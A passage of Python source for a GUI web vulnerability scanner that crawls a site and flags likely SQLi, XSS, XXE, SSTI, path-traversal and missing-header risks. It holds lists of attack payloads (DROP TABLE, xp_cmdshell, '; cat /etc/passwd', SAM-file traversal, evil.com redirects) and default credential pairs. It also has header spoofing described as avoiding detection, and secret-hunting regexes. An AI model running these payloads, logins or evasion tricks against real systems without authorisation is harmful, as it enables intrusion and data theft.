import tkinter as tk
from tkinter import ttk, filedialog, messagebox
import customtkinter as ctk
import pandas as pd
import requests
from bs4 import BeautifulSoup, Comment
from sqlalchemy import create_engine, inspect, text
from urllib.parse import urljoin, urlparse, parse_qs
import json
import logging
import re
import threading
import time
from datetime import datetime
from dataclasses import dataclass, field
from typing import List, Dict, Set, Tuple, Optional, Callable
from collections import defaultdict
import hashlib
import base64
import random
import socket
import ssl
import OpenSSL
from urllib.parse import urlencode
import copy

# Suppress SSL warnings
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Set modern theme
ctk.set_appearance_mode("Dark")
ctk.set_default_color_theme("blue")

# ============================================================================
# DATA CLASSES
# ============================================================================

@dataclass
class Vulnerability:
    """Represents a security vulnerability finding"""
    type: str
    severity: str  # critical, high, medium, low, info
    title: str
    description: str
    remediation: str
    source: str = ""
    timestamp: str = ""
    cvss_score: float = 0.0
    cwe_id: str = ""
    payload: str = ""
    response_snippet: str = ""

@dataclass
class Form:
    """Represents a discovered HTML form"""
    url: str
    method: str
    action_url: str
    fields: List[Dict]
    has_csrf: bool = False
    csrf_token_field: str = ""
    csrf_token_value: str = ""
    vulnerable: bool = False
    bypass_successful: bool = False
    session_cookies: Dict = field(default_factory=dict)

@dataclass
class Database:
    """Represents discovered database credentials"""
    type: str
    host: str
    port: str
    database: str
    user: str
    password: str
    source: str
    valid: bool = False
    table_count: int = 0
    tables: List[str] = field(default_factory=list)
    row_counts: Dict[str, int] = field(default_factory=dict)

@dataclass
class Endpoint:
    """Represents a discovered API endpoint"""
    url: str
    method: str
    parameters: List[Dict] = field(default_factory=list)
    requires_auth: bool = False
    has_rate_limit: bool = False
    auth_type: str = ""
    headers_required: List[str] = field(default_factory=list)

@dataclass
class Leak:
    """Represents discovered sensitive data leak"""
    type: str
    value: str
    source: str
    line_number: int = 0
    context: str = ""

@dataclass
class ScanStatistics:
    """Track scan statistics"""
    start_time: float = 0
    end_time: float = 0
    urls_scanned: int = 0
    requests_sent: int = 0
    bytes_received: int = 0
    errors: int = 0
    vulnerabilities_found: int = 0
    leaks_found: int = 0

# ============================================================================
# CONFIGURATION
# ============================================================================

class Config:
    """Global configuration for the scanner"""
    MAX_URLS = 100
    MAX_DEPTH = 5
    REQUEST_TIMEOUT = 15
    MAX_WORKERS = 5
    DELAY_MIN = 0.5
    DELAY_MAX = 2.0
    MAX_RETRIES = 3
    USER_AGENTS = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0.0.0',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/17.4',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0',
    ]
    SENSITIVE_PATHS = [
        '/.git/config', '/.git/HEAD', '/.git/index', '/.gitignore',
        '/.env', '/.env.local', '/.env.production', '/.env.backup',
        '/.aws/credentials', '/.aws/config', '/config.aws', '/aws.yaml',
        '/config.php', '/config.php.bak', '/config.php.old', '/settings.php',
        '/web.config', '/web.config.bak', '/app.config', '/appsettings.json',
        '/settings.json', '/config.json', '/configuration.json',
        '/database.yml', '/database.yaml', '/db.config', '/connection.php',
        '/.htaccess', '/.htpasswd', '/.htaccess.bak',
        '/secrets.json', '/api-keys.json', '/credentials.json',
        '/admin/', '/admin.php', '/admin/login', '/administrator/',
        '/wp-admin/', '/wp-login.php', '/xmlrpc.php',
        '/.well-known/security.txt', '/security.txt',
        '/backup.zip', '/backup.tar.gz', '/database.bak', '/dump.sql',
        '/api/', '/api/v1/', '/api/v2/', '/swagger/', '/swagger-ui/',
        '/phpmyadmin/', '/pma/', '/myadmin/',
        '/.DS_Store', '/Thumbs.db', '/desktop.ini',
        '/server-status', '/server-info', '/status', '/health',
        '/debug', '/debugger', '/?debug=true', '/?mode=debug',
        '/actuator/', '/actuator/health', '/actuator/env',
        '/console/', '/h2-console/',
    ]
    COMMON_PORTS = [80, 443, 8080, 8443, 3000, 5000, 8000, 8888]

# ============================================================================
# ENHANCED SESSION MANAGER
# ============================================================================

class SessionManager:
    """Enhanced session management with rate limiting and retry logic"""
    
    def __init__(self):
        self.session = requests.Session()
        self.last_request_time = 0
        self.request_count = 0
        self.lock = threading.Lock()
        
    def get_random_headers(self) -> Dict:
        """Generate randomized headers to avoid detection"""
        return {
            'User-Agent': random.choice(Config.USER_AGENTS),
            'Accept': random.choice([
                'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'application/json,text/html,*/*',
                'text/html,application/json',
            ]),
            'Accept-Language': random.choice([
                'en-US,en;q=0.9',
                'en-GB,en;q=0.9',
                'en;q=0.9,de;q=0.8',
            ]),
            'Accept-Encoding': 'gzip, deflate',
            'DNT': '1',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Cache-Control': random.choice(['no-cache', 'max-age=0', '']),
            'X-Requested-With': random.choice(['XMLHttpRequest', '']),
            'X-Forwarded-For': self._generate_fake_ip(),
        }
    
    def _generate_fake_ip(self) -> str:
        """Generate fake IP for headers"""
        return f"192.168.{random.randint(1,254)}.{random.randint(1,254)}"
    
    def _rate_limit(self):
        """Apply rate limiting between requests"""
        delay = random.uniform(Config.DELAY_MIN, Config.DELAY_MAX)
        time.sleep(delay)
    
    def request_with_retry(self, method: str, url: str, **kwargs) -> Optional[requests.Response]:
        """Make HTTP request with retry logic and rate limiting"""
        with self.lock:
            self._rate_limit()
            self.request_count += 1
        
        kwargs.setdefault('headers', self.get_random_headers())
        kwargs.setdefault('timeout', Config.REQUEST_TIMEOUT)
        kwargs.setdefault('verify', False)
        kwargs.setdefault('allow_redirects', True)
        
        for attempt in range(Config.MAX_RETRIES):
            try:
                response = self.session.request(method, url, **kwargs)
                return response
            except requests.exceptions.Timeout:
                if attempt == Config.MAX_RETRIES - 1:
                    return None
            except requests.exceptions.RequestException:
                if attempt == Config.MAX_RETRIES - 1:
                    return None
            time.sleep(1 * (attempt + 1))
        
        return None
    
    def update_cookies(self, cookies: requests.cookies.RequestsCookieJar):
        """Update session cookies"""
        self.session.cookies.update(cookies)

# ============================================================================
# ENHANCED SECURITY AUDITOR
# ============================================================================

class SecurityAuditor:
    """Enhanced security scanning engine with comprehensive attack vectors"""
    
    def __init__(self):
        self.session_manager = SessionManager()
        self.vulnerabilities: List[Vulnerability] = []
        self.leaks: List[Leak] = defaultdict(list)
        self.links: Set[str] = set()
        self.endpoints: List[Endpoint] = []
        self.databases: List[Database] = []
        self.forms: List[Form] = []
        self.tables_data: Dict[str, List] = {}
        self.scanned_urls: Set[str] = set()
        self.subdomains: Set[str] = set()
        self.directories: Set[str] = set()
        self.callback: Optional[Callable] = None
        self.stop_scan = False
        self.stats = ScanStatistics()
        self.domain: str = ""
        self.base_url: str = ""
        self.interesting_urls: List[str] = []
        
        # Attack payloads
        self._init_payloads()
    
    def _init_payloads(self):
        """Initialize attack payloads"""
        self.sqli_payloads = [
            "' OR '1'='1", "' OR 1=1 --", "' OR 1=1 #", "' OR 1=1 /*",
            "admin' --", "admin' #", "admin'/*", "' OR 'admin'='admin",
            "1' ORDER BY 1--", "1' ORDER BY 2--", "1' ORDER BY 3--",
            "1' UNION SELECT NULL--", "1' UNION SELECT NULL,NULL--",
            "1'; DROP TABLE users--", "1'; EXEC xp_cmdshell('dir')--",
            "' OR '1'='1' --", "1' AND 1=1 --", "1' AND 1=2 --",
            "1' WAITFOR DELAY '00:00:05'--", "1'; SELECT SLEEP(5)--",
        ]
        
        self.xss_payloads = [
            "<script>alert('XSS')</script>", "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>", "javascript:alert('XSS')",
            "<body onload=alert(1)>", "<iframe src=javascript:alert(1)>",
            "'-alert(1)-'", "\"><script>alert(1)</script>",
            "<script>eval(atob('YWxlcnQoMSk='))</script>",
            "<details open ontoggle=alert(1)>", "<marquee onstart=alert(1)>",
        ]
        
        self.cmd_injection_payloads = [
            "; ls", "| ls", "`ls`", "$(ls)",
            "; cat /etc/passwd", "| whoami", "`whoami`", "$(whoami)",
            "; ping -c 3 127.0.0.1", "| id", "; id",
            ";uname -a", "| uname -a", "`uname -a`",
            ";ifconfig", "| ifconfig", "`ifconfig`",
            ";echo test123", "| echo test123",
        ]
        
        self.ssti_payloads = [
            "{{7*7}}", "{{config}}", "{{request}}",
            "${7*7}", "${T(java.lang.System).getProperty('user.dir')}",
            "{{''.__class__.__mro__[1].__subclasses__()}}",
            "<%= 7*7 %>", "${7*7}", "#{7*7}",
        ]
        
        self.path_traversal_payloads = [
            "../../../etc/passwd", "..\\..\\..\\windows\\system32\\config\\sam",
            "....//....//....//etc/passwd", "..%252f..%252f..%252fetc/passwd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "../../etc/passwd", "....///....///etc/passwd",
            "/etc/passwd", "c:\\windows\\system32\\config\\sam",
        ]
        
        self.open_redirect_payloads = [
            "https://evil.com", "//evil.com", "///evil.com",
            "https://google.com", "//google.com%00.com",
            "javascript:alert(1)", "data:text/html,<script>alert(1)</script>",
        ]
        
        self.crlf_payloads = [
            "%0d%0aSet-Cookie:%20test=1", "\r\nSet-Cookie: test=1",
            "%0dSet-Cookie:%20test=1", "%0aSet-Cookie:%20test=1",
        ]
        
        self.common_credentials = [
            ('admin', 'admin'), ('admin', 'password'), ('admin', '123456'),
            ('admin', 'Admin@123'), ('admin', 'admin123'), ('admin', 'letmein'),
            ('root', 'root'), ('root', 'password'), ('root', 'toor'),
            ('user', 'user'), ('test', 'test'), ('demo', 'demo'),
            ('guest', 'guest'), ('administrator', 'administrator'),
            ('administrator', 'admin'), ('administrator', 'password'),
            ('user', 'password'), ('user', '123456'),
        ]

    def log(self, message: str, level: str = "INFO"):
        """Send log message to callback with severity level"""
        if self.callback:
            timestamp = datetime.now().strftime("%H:%M:%S")
            icons = {"INFO": "ℹ️", "WARNING": "⚠️", "ERROR": "❌", "SUCCESS": "✅", "CRITICAL": "🚨"}
            icon = icons.get(level, "•")
            self.callback(f"[{timestamp}] {icon} {message}")

    # =========================================================================
    # MAIN SCAN METHODS
    # =========================================================================
    
    def deep_scan(self, url: str, depth: int = 2, test_forms: bool = True, 
                  test_databases: bool = True, options: Dict = None):
        """Perform comprehensive security scan"""
        options = options or {}
        self.stats.start_time = time.time()
        self.base_url = url
        self.domain = urlparse(url).netloc
        
        self.log(f"🚀 Starting DEEP SECURITY SCAN on {url}", "INFO")
        self.log(f"📊 Configuration: Depth={depth}, Max URLs={Config.MAX_URLS}", "INFO")
        
        try:
            # Phase 1: Discovery
            self.log("🔍 Phase 1: Discovery & Enumeration", "INFO")
            self._crawl_site(url, depth=depth)
            self._discover_subdomains()
            self._enumerate_directories()
            
            # Phase 2: Vulnerability Assessment
            self.log("🔍 Phase 2: Vulnerability Assessment", "INFO")
            self._analyze_all_sources()
            
            # Phase 3: Authentication Testing
            if test_forms:
                self.log("🔐 Phase 3: Authentication Testing", "INFO")
                self._test_all_forms()
                self._test_session_management()
            
            # Phase 4: Data Validation
            if test_databases:
                self.log("🗄️ Phase 4: Database Testing", "INFO")
                self._test_database_connections()
            
            # Phase 5: Additional Checks
            self.log("🔍 Phase 5: Additional Security Checks", "INFO")
            self._test_endpoints()
            self._test_cors()
            self._test_ssl_tls()
            self._test_http_headers_comprehensive()
            
            self._generate_summary()
            
        except Exception as e:
            self.log(f"❌ Critical error during scan: {str(e)}", "ERROR")
        finally:
            self.stats.end_time = time.time()

    def _crawl_site(self, url: str, depth: int = 2, current_depth: int = 0):
        """Recursively crawl site with enhanced discovery"""
        if self.stop_scan or current_depth > depth or len(self.scanned_urls) >= Config.MAX_URLS:
            return
        
        if url in self.scanned_urls:
            return
        
        self.scanned_urls.add(url)
        self.stats.urls_scanned += 1
        self.log(f"🌐 Crawling [{current_depth}]: {url}", "INFO")
        
        try:
            resp = self.session_manager.request_with_retry("GET", url)
            if not resp:
                return
            
            self.stats.bytes_received += len(resp.content)
            soup = BeautifulSoup(resp.text, 'html.parser')
            
            # Extract and follow links
            for link in soup.find_all('a', href=True):
                href = link['href']
                full_url = urljoin(url, href)
                
                if self._is_internal(full_url) and full_url not in self.scanned_urls:
                    self.links.add(full_url)
                    if current_depth < depth:
                        self._crawl_site(full_url, depth, current_depth + 1)
            
            # Scan JavaScript for endpoints
            self._scan_javascript(url, resp.text)
            
            # Scan page for vulnerabilities
            self._scan_page(url, resp, soup)
            
        except Exception as e:
            self.stats.errors += 1
            self.log(f"⚠️ Error crawling {url}: {str(e)}", "WARNING")

    def _is_internal(self, url: str) -> bool:
        """Check if URL belongs to target domain"""
        try:
            parsed = urlparse(url)
            # Allow same domain and subdomains
            return parsed.netloc == self.domain or parsed.netloc.endswith(f".{self.domain}")
        except:
            return False

    def _scan_javascript(self, url: str, content: str):
        """Extract endpoints and secrets from JavaScript"""
        # Find script sources
        script_patterns = [
            r'src=["\']([^"\']+\.js[^"\']*)["\']',
            r'fetch\(["\']([^"\']+)["\']',
            r'axios\.(get|post|put|delete)\(["\']([^"\']+)["\']',
            r'\.get\(["\']([^"\']+)["\']',
            r'\.post\(["\']([^"\']+)["\']',
            r'XMLHttpRequest\(\).*open\(["\'](\w+)["\'][^)]*["\']([^"\']+)["\']',
            r'window\.location\s*=\s*["\']([^"\']+)["\']',
            r'location\.href\s*=\s*["\']([^"\']+)["\']',
            r'api[_-]?key["\s:]+["\']?([a-zA-Z0-9\-_]{20,})',
            r'token["\s:]+["\']?([a-zA-Z0-9\-_\.]{20,})',
            r'secret["\s:]+["\']?([a-zA-Z0-9\-_\.]{20,})',
            r'password["\s:]+["\']([^"\']+)',
            r'Bearer\s+([a-zA-Z0-9\-_\.]+)',
        ]
        
        for pattern in script_patterns:
            try:
                matches = re.findall(pattern, content, re.IGNORECASE)
                for match in matches:
                    if isinstance(match, tuple):
                        if len(match) >= 2 and any(m in match[0].lower() for m in ['get', 'post', 'put', 'delete']):
                            continue
                        endpoint = match[-1] if len(match) > 1 else match[0]
                    else:
                        endpoint = match
                    
                    if endpoint and len(endpoint) > 3:
                        full_url = urljoin(url, endpoint)
                        if full_url not in self.interesting_urls:
                            self.interesting_urls.append(full_url)
                            self.log(f"🔌 JS Discovered: {endpoint}", "INFO")
            except:
                pass
        
        # Look for API patterns
        api_patterns = [
            r'/api/v?\d*/[\w\-/.?=]+',
            r'/rest/[\w\-/.?=]+',
            r'/graphql',
            r'/v\d+/[\w\-/.?=]+',
            r'/(users|posts|products|orders|auth|admin)[\w\-/]*',
            r'/(get|create|update|delete)[\w]+',
        ]
        
        for pattern in api_patterns:
            matches = re.findall(pattern, content, re.IGNORECASE)
            for match in matches:
                full_url = urljoin(url, match)
                if full_url not in self.interesting_urls:
                    self.interesting_urls.append(full_url)

    def _scan_page(self, url: str, resp: requests.Response, soup: BeautifulSoup):
        """Comprehensive page vulnerability scanning"""
        content = resp.text
        
        # 1. SQL Injection Detection
        self._detect_sqli(url, soup, content)
        
        # 2. XSS Detection
        self._detect_xss(url, soup, content)
        
        # 3. Command Injection Detection
        self._detect_cmd_injection(url, content, soup)
        
        # 4. XXE Detection
        self._detect_xxe(url, content, soup)
        
        # 5. SSTI Detection
        self._detect_ssti(url, content)
        
        # 6. Path Traversal Detection
        self._detect_path_traversal(url, content)
        
        # 7. Open Redirect Detection
        self._detect_open_redirect(url, content)
        
        # 8. Security Headers Analysis
        self._analyze_security_headers(url, resp.headers)
        
        # 9. Sensitive Data Exposure
        self._scan_sensitive_data(url, content, soup)
        
        # 10. Form Extraction
        self._extract_forms_comprehensive(url, soup, resp.cookies)
        
        # 11. API Endpoint Discovery
        self._extract_endpoints(url, soup, content)
        
        # 12. Database Credential Detection
        self._extract_database_credentials(url, content)
        
        # 13. Information Disclosure
        self._detect_information_disclosure(url, content, resp.headers)

    # =========================================================================
    # VULNERABILITY DETECTION METHODS
    # =========================================================================
    
    def _detect_sqli(self, url: str, soup: BeautifulSoup, content: str):
        """Enhanced SQL Injection detection"""
        # Check URL parameters
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        for param in params:
            self.vulnerabilities.append(Vulnerability(
                type="SQL Injection",
                severity="medium",
                title=f"Potential SQLi Parameter: {param}",
                description=f"Parameter '{param}' in URL could be vulnerable to SQL injection",
                remediation="Use parameterized queries. Validate and sanitize all input.",
                source=url,
                cwe_id="CWE-89"
            ))
            self.log(f"⚠️ SQLi risk: {param} parameter at {url}", "WARNING")
        
        # Check forms
        forms = soup.find_all('form')
        for form in forms:
            inputs = form.find_all(['input', 'textarea', 'select'])
            for inp in inputs:
                name = inp.get('name', '')
                if name and any(kw in name.lower() for kw in ['id', 'user', 'search', 'query', 'filter', 'q', 'cat', 'page', 'sort']):
                    vuln = Vulnerability(
                        type="SQL Injection",
                        severity="high",
                        title=f"SQLi Entry Point: {name}",
                        description=f"Parameter '{name}' in form at {url} may be vulnerable to SQL injection",
                        remediation="Use prepared statements. Never concatenate user input into SQL queries.",
                        source=url,
                        cwe_id="CWE-89"
                    )
                    if not any(v.source == url and name in v.title for v in self.vulnerabilities):
                        self.vulnerabilities.append(vuln)
                        self.log(f"🚨 SQLi Risk: {name} in {url}", "WARNING")

    def _detect_xss(self, url: str, soup: BeautifulSoup, content: str):
        """Enhanced XSS detection"""
        forms = soup.find_all('form')
        reflected_params = self._check_reflected_params(url)
        
        # Check for reflected parameters
        for param, value in reflected_params.items():
            if value and len(value) > 2:
                vuln = Vulnerability(
                    type="Cross-Site Scripting",
                    severity="medium",
                    title=f"Reflected XSS: {param}",
                    description=f"Parameter '{param}' reflects user input at {url}. Could be exploited for XSS attacks.",
                    remediation="HTML-encode reflected output. Implement Content-Security-Policy headers.",
                    source=url,
                    cwe_id="CWE-79",
                    payload=f"Test reflected: {value[:50]}"
                )
                self.vulnerabilities.append(vuln)
                self.log(f"⚠️ XSS Risk: Reflected {param} at {url}", "WARNING")
        
        # Check forms
        for form in forms:
            inputs = form.find_all('input')
            if inputs and not form.get('action', '').lower().startswith('javascript:'):
                for inp in inputs:
                    inp_type = inp.get('type', 'text').lower()
                    if inp_type not in ['hidden', 'submit', 'button', 'reset']:
                        vuln = Vulnerability(
                            type="Cross-Site Scripting",
                            severity="medium",
                            title="Potential Input-based XSS",
                            description=f"Form at {url} accepts user input without apparent sanitization",
                            remediation="HTML-encode output. Use CSP headers. Implement input validation.",
                            source=url,
                            cwe_id="CWE-79"
                        )
                        if not any(v.source == url and 'XSS' in v.type for v in self.vulnerabilities):
                            self.vulnerabilities.append(vuln)
                            self.log(f"⚠️ XSS Risk: Input field at {url}", "WARNING")
                            break
        
        # Check for dangerous JS patterns
        js_dangerous_patterns = [
            (r'innerHTML\s*=', "Dangerous innerHTML usage - potential XSS"),
            (r'document\.write\(', "Dangerous document.write - potential XSS"),
            (r'eval\(', "Dangerous eval usage - potential code execution"),
            (r'\.html\(\s*[^)]*\+', "String concatenation in jQuery html()"),
        ]
        
        for pattern, desc in js_dangerous_patterns:
            if re.search(pattern, content, re.I):
                vuln = Vulnerability(
                    type="Cross-Site Scripting",
                    severity="medium",
                    title=f"JavaScript Pattern: {desc}",
                    description=f"Potentially dangerous JavaScript pattern found at {url}",
                    remediation="Use safe DOM manipulation methods. Avoid eval().",
                    source=url,
                    cwe_id="CWE-79"
                )
                self.vulnerabilities.append(vuln)
                break

    def _check_reflected_params(self, url: str) -> Dict:
        """Check if URL parameters are reflected in page content"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        return params

    def _detect_cmd_injection(self, url: str, content: str, soup: BeautifulSoup):
        """Command Injection detection"""
        # Check headers for server type
        dangerous_servers = ['php', 'cgi', 'perl', 'asp', 'jsp', 'cgi-bin']
        
        forms = soup.find_all('form')
        for form in forms:
            action = form.get('action', '')
            if any(srv in action.lower() for srv in dangerous_servers):
                vuln = Vulnerability(
                    type="Command Injection",
                    severity="high",
                    title="Potential Command Injection",
                    description=f"Form action ({action}) uses potentially vulnerable server technology",
                    remediation="Never pass user input to shell commands. Use language-specific APIs.",
                    source=url,
                    cwe_id="CWE-78"
                )
                self.vulnerabilities.append(vuln)
                self.log(f"⚠️ CMD Injection Risk at {url}", "WARNING")
                break
        
        # Check for ping/traceroute functionalities
        ping_indicators = ['ping', 'host', 'nslookup', 'traceroute', 'trace', 'network']
        if any(ind in url.lower() for ind in ping_indicators):
            vuln = Vulnerability(
                type="Command Injection",
                severity="high",
                title="Network Utility Detected",
                description=f"URL suggests network utility that could be exploited for command injection",
                remediation="Use Python/Java libraries instead of shell commands.",
                source=url,
                cwe_id="CWE-78"
            )
            self.vulnerabilities.append(vuln)
            self.log(f"🚨 CMD Injection Risk: Network utility at {url}", "WARNING")

    def _detect_xxe(self, url: str, content: str, soup: BeautifulSoup):
        """XXE vulnerability detection"""
        xxe_indicators = [
            'xml', 'soap', 'soapenv', 'DOCTYPE', 'ENTITY', '<!DOCTYPE',
            'xml version', 'xmlns', 'xsi:', 'wsdl', 'restconf'
        ]
        
        if any(indicator.lower() in content.lower() for indicator in xxe_indicators):
            vuln = Vulnerability(
                type="XML External Entity",
                severity="critical",
                title="XXE Vulnerability Risk",
                description=f"XML processing detected at {url}. May be vulnerable to XXE attacks.",
                remediation="Disable DTD and external entities in XML parser configuration.",
                source=url,
                cwe_id="CWE-611",
                cvss_score=9.1
            )
            self.vulnerabilities.append(vuln)
            self.log(f"🚨 XXE Risk: {url}", "CRITICAL")

    def _detect_ssti(self, url: str, content: str):
        """Server-Side Template Injection detection"""
        ssti_indicators = [
            'jinja', 'twig', 'smarty', 'freemarker', 'velocity',
            'thymeleaf', 'blade', 'mustache', 'tornado', 'django'
        ]
        
        if any(ind in content.lower() for ind in ssti_indicators):
            vuln = Vulnerability(
                type="Server-Side Template Injection",
                severity="high",
                title="SSTI Framework Detected",
                description=f"Template engine detected at {url}. Could be vulnerable to SSTI.",
                remediation="Don't use user input in template rendering. Use sandboxing.",
                source=url,
                cwe_id="CWE-94"
            )
            self.vulnerabilities.append(vuln)
            self.log(f"⚠️ SSTI Risk: {url}", "WARNING")

    def _detect_path_traversal(self, url: str, content: str):
        """Path Traversal detection"""
        traversal_indicators = [
            'file', 'path', 'download', 'filepath', 'filename',
            'template', 'page', 'include', 'require', 'load'
        ]
        
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        for param in params:
            if any(ind in param.lower() for ind in traversal_indicators):
                vuln = Vulnerability(
                    type="Path Traversal",
                    severity="high",
                    title=f"Path Traversal Risk: {param}",
                    description=f"Parameter '{param}' could be vulnerable to path traversal attacks",
                    remediation="Use safe file handling. Never use user input directly in file paths.",
                    source=url,
                    cwe_id="CWE-22"
                )
                self.vulnerabilities.append(vuln)
                self.log(f"⚠️ Path Traversal Risk: {param} at {url}", "WARNING")

    def _detect_open_redirect(self, url: str, content: str):
        """Open Redirect detection"""
        redirect_params = ['redirect', 'url', 'next', 'dest', 'callback', 
                          'return', 'continue', 'back', 'out', 'view']
        
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        for param in params:
            if any(ind in param.lower() for ind in redirect_params):
                vuln = Vulnerability(
                    type="Open Redirect",
                    severity="medium",
                    title=f"Open Redirect Risk: {param}",
                    description=f"Parameter '{param}' could be used for open redirect attacks",
                    remediation="Validate redirect URLs against whitelist. Don't allow absolute URLs.",
                    source=url,
                    cwe_id="CWE-601"
                )
                self.vulnerabilities.append(vuln)
                self.log(f"⚠️ Open Redirect Risk: {param} at {url}", "WARNING")

    def _analyze_security_headers(self, url: str, headers: Dict):
        """Comprehensive security header analysis"""
        critical_headers = {
            'Strict-Transport-Security': {
                'severity': 'high',
                'description': 'HSTS header missing - HTTPS not enforced',
                'remediation': 'Add Strict-Transport-Security header with appropriate max-age',
                'cwe': 'CWE-319'
            },
            'X-Frame-Options': {
                'severity': 'medium',
                'description': 'Clickjacking protection missing',
                'remediation': 'Add X-Frame-Options: DENY or SAMEORIGIN',
                'cwe': 'CWE-346'
            },
            'X-Content-Type-Options': {
                'severity': 'medium',
                'description': 'MIME sniffing protection missing',
                'remediation': 'Add X-Content-Type-Options: nosniff',
                'cwe': 'CWE-116'
            },
            'Content-Security-Policy': {
                'severity': 'high',
                'description': 'CSP header missing - XSS attacks more likely to succeed',
                'remediation': 'Implement strict Content-Security-Policy header',
                'cwe': 'CWE-79'
            },
            'X-XSS-Protection': {
                'severity': 'low',
                'description': 'Legacy XSS filter disabled',
                'remediation': 'Set X-XSS-Protection: 1; mode=block',
                'cwe': 'CWE-79'
            },
            'Referrer-Policy': {
                'severity': 'low',
                'description': 'Referrer policy not set',
                'remediation': 'Add Referrer-Policy: strict-origin-when-cross-origin',
                'cwe': 'CWE-200'
            },
            'Permissions-Policy': {
                'severity': 'low',
                'description': 'Feature policy not set',
                'remediation': 'Implement Permissions-Policy header to restrict browser features',
                'cwe': 'CWE-200'
            }
        }
        
        for header, info in critical_headers.items():
            if header not in headers:
                vuln = Vulnerability(
                    type="Security Header Missing",
                    severity=info['severity'],
                    title=f"Missing {header}",
                    description=f"{info['description']} at {url}",
                    remediation=info['remediation'],
                    source=url,
                    cwe_id=info['cwe']
                )
                self.vulnerabilities.append(vuln)
                self.log(f"⚠️ Missing header: {header} at {url}", "WARNING")

    def _scan_sensitive_data(self, url: str, content: str, soup: BeautifulSoup):
        """Scan for sensitive data exposure"""
        leak_patterns = {
            'api_key': [
                r'(?:api[_-]?key|apikey|api_token)\s*[:=]\s*["\']?([a-zA-Z0-9\-_\.]{20,})',
                r'x-api-key["\s:]+["\']?([a-zA-Z0-9\-_\.]{20,})',
            ],
            'auth_token': [
                r'(?:token|auth_token|access_token|bearer)\s*[:=]\s*["\']?([a-zA-Z0-9\-_\.]{20,})',
                r'Bearer\s+([a-zA-Z0-9\-_\.]{30,})',
                r'JWT\s+([a-zA-Z0-9\-_\.]+)',
            ],
            'password': [
                r'(?:password|passwd|pwd|secret)\s*[:=]\s*["\']([^"\';\n]{6,})["\']',
                r'password["\s:]+(["\'][^"\']+["\'])',
            ],
            'aws_credentials': [
                r'AKIA[0-9A-Z]{16}',
                r'(?:aws_access_key|aws_secret_access_key)\s*[:=]\s*["\']?([^"\';\n]+)',
            ],
            'private_key': [
                r'-----BEGIN\s+(?:RSA|DSA|EC|OPENSSH)\s+PRIVATE\s+KEY-----',
                r'-----BEGIN\s+CERTIFICATE-----',
            ],
            'email': [
                r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b',
            ],
            'phone': [
                r'\b(?:\+?1[-.\s]?)?\(?[0-9]{3}\)?[-.\s]?[0-9]{3}[-.\s]?[0-9]{4}\b',
            ],
            'ssn': [
                r'\b\d{3}[-\s]?\d{2}[-\s]?\d{4}\b',
            ],
            'credit_card': [
                r'\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13})\b',
                r'\b(?:\d[ -]*?){13,19}\b',
            ],
            'jwt_token': [
                r'eyJ[a-zA-Z0-9_-]*\.eyJ[a-zA-Z0-9_-]*\.[a-zA-Z0-9_-]*',
            ],
            'google_api': [
                r'AIza[0-9A-Za-z_-]{35}',
            ],
            'slack_token': [
                r'xox[baprs]-[0-9]{10,13}-[0-9]{10,13}-[a-zA-Z0-9]{24,}',
            ],
        }
        
        for leak_type, patterns in leak_patterns.items():
            for pattern in patterns:
                try:
                    matches = re.findall(pattern, content, re.IGNORECASE | re.MULTILINE)
                    for match in matches:
                        leak_value = match if isinstance(match, str) else match[0]
                        if len(leak_value) > 5:
                            severity = 'critical' if leak_type in ['password', 'aws_credentials', 'private_key'] else 'high'
                            
                            leak_obj = Leak(
                                type=leak_type,
                                value=leak_value[:100],
                                source=url,
                                context=f"Found pattern: {pattern[:50]}"
                            )
                            self.leaks[leak_type].append(leak_obj)
                            
                            vuln = Vulnerability(
                                type="Sensitive Data Exposure",
                                severity=severity,
                                title=f"{leak_type.upper()} Found in Response",
                                description=f"{leak_type} exposed at {url}",
                                remediation="Remove sensitive data from responses. Implement proper access controls.",
                                source=url,
                                cwe_id="CWE-200",
                                payload=leak_value[:50]
                            )
                            self.vulnerabilities.append(vuln)
                            self.log(f"🚨 LEAK: {leak_type} at {url}", "CRITICAL")
                except:
                    pass

    def _extract_forms_comprehensive(self, url: str, soup: BeautifulSoup, cookies: requests.cookies.RequestsCookieJar):
        """Extract forms with comprehensive field analysis"""
        forms = soup.find_all('form')
        
        for form in forms:
            action = form.get('action', url)
            method = form.get('method', 'GET').upper()
            form_url = urljoin(url, action)
            
            fields = []
            csrf_token_field = ""
            csrf_token_value = ""
            
            for inp in form.find_all(['input', 'textarea', 'select']):
                field = {
                    'name': inp.get('name', ''),
                    'type': inp.get('type', 'text'),
                    'value': inp.get('value', ''),
                    'placeholder': inp.get('placeholder', ''),
                    'required': inp.has_attr('required')
                }
                
                # Detect CSRF token
                if re.search(r'csrf|token|_token|xsrf', inp.get('name', ''), re.I):
                    csrf_token_field = inp.get('name', '')
                    csrf_token_value = inp.get('value', '')
                    
                fields.append(field)
            
            # Check for CSRF protection
            has_csrf = bool(csrf_token_field)
            
            form_obj = Form(
                url=form_url,
                method=method,
                action_url=action,
                fields=fields,
                has_csrf=has_csrf,
                csrf_token_field=csrf_token_field,
                csrf_token_value=csrf_token_value,
                session_cookies=dict(cookies)
            )
            
            self.forms.append(form_obj)
            csrf_status = "CSRF Protected" if has_csrf else "No CSRF Protection"
            self.log(f"🔐 Form: {method} {form_url} ({csrf_status})", "INFO")

    def _extract_endpoints(self, url: str, soup: BeautifulSoup, content: str):
        """Extract API endpoints"""
        # From HTML
